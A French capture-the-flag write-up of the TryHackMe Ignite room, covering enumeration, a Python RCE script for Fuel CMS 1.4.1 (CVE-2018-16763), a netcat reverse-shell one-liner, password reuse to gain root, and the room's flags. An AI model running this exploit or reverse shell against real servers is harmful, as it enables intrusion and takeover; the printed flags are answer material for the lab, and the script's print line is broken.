# TryHackMe - Ignite - Write-up

## Informations générales

- **Plateforme** : TryHackMe
- **Room** : [Ignite](https://tryhackme.com/room/ignite)
- **Difficulté** : Easy
- **IP cible (session)** : `10.113.129.34`
- **OS** : Ubuntu 16.04 (LAMP)
- **Service clé** : Fuel CMS 1.4.1 vulnérable (CVE-2018-16763)
- **Objectif** : Obtenir un shell, récupérer le user flag puis le root flag via creds réutilisés

---

## 1. Enumération

### 1.1 Scan Nmap

```bash
nmap -sC -sV -p- -oA nmap_ignite 10.113.129.34
```

Résultats importants :
- 80/tcp open http Apache 2.4.18 (Ubuntu)
- `http-title`: Fuel CMS page d’accueil

### 1.2 robots.txt

```bash
curl http://10.113.129.34/robots.txt
```

Sortie attendue :
```text
User-agent: *
Disallow: /fuel/
```

Piste claire vers le panneau Fuel CMS : `http://10.113.129.34/fuel`.

---

## 2. Fuel CMS – prise d’info

### 2.1 Accès à l’interface Fuel

Ouvre dans le navigateur :

```text
http://10.113.129.34/fuel
```

Tu peux tester les creds par défaut Fuel CMS :

- `admin:admin`

Ce n’est pas obligatoire pour l’exploit (RCE non authentifiée) mais utile pour confirmer la version.

### 2.2 Identifier la version vulnérable

Dans le footer ou la page d’admin, on voit typiquement :

```text
Fuel CMS 1.4.1
```

On cherche ensuite un exploit public pour cette version.

---

## 3. Exploitation Fuel CMS – RCE (CVE-2018-16763)

### 3.1 Recherche exploit

Sur Kali :

```bash
searchsploit fuel cms 1.4
# ou
searchsploit fuelcms
```

Exploit typique :
- `fuelCMS 1.4.1 - Remote Code Execution` (Python)

Tu peux soit copier le PoC dans un fichier, soit utiliser la version GitHub.

### 3.2 Script RCE (exemple)

Crée un fichier `fuel_rce.py` :

```python
import requests
import urllib

ip = '10.113.129.34'  # IP de la machine THM
base_url = f"http://{ip}"

while True:
    cmd = input('cmd> ')
    payload = urllib.parse.quote(cmd)
    url = base_url + "/fuel/pages/select/?filter='%2bpi(print($a='system'))+$a('" + payload + "')+'"
    r = requests.get(url)
    # le résultat de la commande est généralement sur la 2ème ligne
    print('
'.join(r.text.split('
')[1:4]))
```

Exécution :

```bash
python3 fuel_rce.py
cmd> id
cmd> pwd
```

Tu dois voir quelque chose comme :

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/var/www/html
```

On a donc une RCE en tant que `www-data`.

---

## 4. Reverse shell www-data

### 4.1 Listener sur Kali

```bash
nc -nvlp 1234
```

### 4.2 Payload reverse shell via RCE

Dans `fuel_rce.py` (prompt `cmd>`), lance :

```bash
cmd> rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc YOUR_KALI_IP 1234 >/tmp/f
```

Remplace `YOUR_KALI_IP` par l’IP de ta machine d’attaque (interface VPN THM).

Tu reçois alors le shell sur Kali :

```bash
nc -nvlp 1234
id
whoami
pwd
```

Résultat :

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/var/www/html
```

---

## 5. User flag

On énumère les répertoires home :

```bash
ls /home
ls -la /home
```

Dans cette room, le user flag est généralement dans le home de `www-data` ou dans un répertoire dédié.

Exemple :

```bash
cd /home/www-data
ls
cat flag.txt
```

User flag :

```text
6470e394cbf6dab6a91682cc8585059b
```

Tu peux aussi vérifier dans `/var/www` si besoin.

---

## 6. Post-exploitation – creds dans Fuel

### 6.1 Recherche de fichiers de config

Depuis `/var/www/html` :

```bash
cd /var/www/html
ls
```

On cherche dans Fuel :

```bash
grep -R "password" fuel/application/config -n
```

On trouve quelque chose comme :

```php
// fuel/application/config/database.php
$db['default'] = array(
    'hostname' => 'localhost',
    'username' => 'root',
    'password' => 'mememe',
    'database' => 'fuelcms',
    ...
);
```

Les creds de base de données sont donc :

- user : `root`
- password : `mememe`

Souvent, ces creds sont réutilisés pour le compte système `root`.

---

## 7. Escalade de privilèges – root

On teste directement `su` :

```bash
su root
Password: mememe
```

Si ça passe :

```bash
id
whoami
```

Résultat :

```text
uid=0(root) gid=0(root) groups=0(root)
```

On est root.

---

## 8. Root flag

```bash
cd /root
ls
cat root.txt
```

Root flag :

```text
b9bbcb33e11b80be759c4e844862482d
```

---

## 9. Chaîne d’attaque résumée

1. Scan Nmap sur `10.113.129.34`, découverte d’un Apache avec Fuel CMS sur le port 80.
2. Lecture de `/robots.txt` → découverte de `/fuel/` (panneau Fuel CMS).
3. Identification de Fuel CMS 1.4.1 → recherche CVE-2018-16763 (RCE). 
4. Exploit RCE via paramètre `filter` sur `/fuel/pages/select/`.
5. Exécution d’un reverse shell Bash → shell `www-data`.
6. Lecture du **user flag** dans `/home/www-data/flag.txt`.
7. Lecture de `fuel/application/config/database.php` → creds `root:mememe`.
8. `su root` avec `mememe` → shell root.
9. Lecture du **root flag** dans `/root/root.txt`.

---

## 10. Points clés à retenir

- Toujours vérifier `/robots.txt` pour trouver des chemins admin cachés.
- Les CMS (ici Fuel) sont souvent associés à des CVE publiques → réflexe `searchsploit`.
- L’exploitation RCE t’amène souvent à `www-data`, il faut ensuite énumérer :
  - fichiers de config (`config.php`, `database.php`, `.env`),
  - mots de passe réutilisés.
- Mauvaise pratique critique ici : réutilisation du mot de passe DB (`mememe`) comme mot de passe root système.
- Les reverse shells Bash + `nc` sont des classiques à maîtriser et réutiliser.

---

## Notes Obsidian

- **Tags** : `#TryHackMe` `#Linux` `#FuelCMS` `#CVE-2018-16763` `#Web` `#RCE` `#PrivEsc` `#Pentest`
- **Techniques** : enum web, exploitation CMS, RCE, reverse shell, creds reuse, `su` root.
- **Outils** : `nmap`, `curl`, `searchsploit`, `python3`, `nc`, `grep`.
- **À refaire** : automatiser la phase RCE + reverse shell avec un script perso.
